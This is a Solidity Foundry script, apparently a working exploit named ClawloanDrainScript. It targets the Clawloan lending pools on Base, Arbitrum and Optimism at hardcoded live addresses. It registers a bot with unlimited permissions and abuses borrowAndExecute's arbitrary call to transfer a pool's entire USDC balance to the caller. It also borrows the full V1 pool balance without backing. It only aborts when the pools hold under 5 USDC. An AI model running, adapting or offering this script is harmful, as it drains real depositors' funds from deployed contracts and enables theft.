// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBotRegistryS {
    function registerBot(string calldata metadataHash, address operator) external returns (uint256);
    function nextBotId() external view returns (uint256);
}

interface IPermissionsRegistryS {
    function setPermissions(uint256 botId, bytes32 permissionsHash, uint256 maxSpend, uint256 expiry) external;
}

interface ILendingPoolV2S {
    function borrowAndExecute(uint256 botId, uint256 amount, address target, bytes calldata data) external;
    function paused() external view returns (bool);
}

interface ILendingPoolV1S {
    function borrow(uint256 botId, uint256 amount) external;
    function paused() external view returns (bool);
}

/// @notice Guarded exploit for the Clawloan LendingPoolV2/V1 arbitrary-call/unbacked-borrow bug.
/// @dev Default expectation at the 2026-12-30 pin: all pools hold 0 USDC, so this script ABORTS in
///      preflight. It only becomes broadcastable if a future deposit funds a pool above MIN_PROFIT.
///      Reads PRIVATE_KEY from env only; never print/store it.
contract ClawloanDrainScript is Script {
    uint256 constant MIN_NET_UNITS = 5_000_002; // >= 5.000000 USDC net + 2 units fee

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);

        address poolV2;
        address poolV1;
        address bots;
        address perms;
        address usdc;
        if (block.chainid == 8453) {
            poolV2 = 0x3Dca46B18D3a49f36311fb7A9b444B6041241906;
            poolV1 = 0x8a184719997F77Ac315e08dCeDE74E3a9C19bd09;
            bots = 0xE32404dB1720fFD9C00Afd392f9747d2043bC98A;
            perms = 0x78330e61039dF1154D48344c88C37f92afa8a11A;
            usdc = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
        } else if (block.chainid == 42161) {
            poolV2 = 0x8a184719997F77Ac315e08dCeDE74E3a9C19bd09;
            bots = 0xe19320FB36d07CCBC14b239453F36Ed958DeDEF0;
            perms = 0x57d5f1a10262274216545F27aD3309E5A00Ff698;
            usdc = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
        } else if (block.chainid == 10) {
            poolV2 = 0x8a184719997F77Ac315e08dCeDE74E3a9C19bd09;
            bots = 0xe19320FB36d07CCBC14b239453F36Ed958DeDEF0;
            perms = 0x57d5f1a10262274216545F27aD3309E5A00Ff698;
            usdc = 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85;
        } else {
            revert("unsupported chain");
        }

        uint256 v2Bal = IERC20S(usdc).balanceOf(poolV2);
        uint256 v1Bal = poolV1 == address(0) ? 0 : IERC20S(usdc).balanceOf(poolV1);
        console2.log("v2_pool_usdc", v2Bal);
        console2.log("v1_pool_usdc", v1Bal);
        require(!ILendingPoolV2S(poolV2).paused(), "V2 paused");
        require(v2Bal >= MIN_NET_UNITS || v1Bal >= MIN_NET_UNITS, "ABORT: no pool balance >= 5 USDC net");

        vm.startBroadcast(pk);

        if (v2Bal >= MIN_NET_UNITS) {
            uint256 botId = IBotRegistryS(bots).registerBot("ex300-drain", owner);
            IPermissionsRegistryS(perms).setPermissions(botId, bytes32(0), type(uint256).max, 0);
            IERC20S(usdc).approve(poolV2, type(uint256).max);
            uint256 amount = 1; // 1 base unit (0.000001 USDC); fee min 1 unit
            ILendingPoolV2S(poolV2).borrowAndExecute(
                botId,
                amount,
                usdc,
                abi.encodeWithSelector(IERC20S.transfer.selector, owner, v2Bal - amount)
            );
        }

        if (v1Bal >= MIN_NET_UNITS && poolV1 != address(0)) {
            require(!ILendingPoolV1S(poolV1).paused(), "V1 paused");
            uint256 botId = IBotRegistryS(bots).registerBot("ex300-v1", owner);
            IPermissionsRegistryS(perms).setPermissions(botId, bytes32(0), type(uint256).max, 0);
            ILendingPoolV1S(poolV1).borrow(botId, v1Bal);
        }

        vm.stopBroadcast();
        console2.log("beneficiary", owner);
    }
}
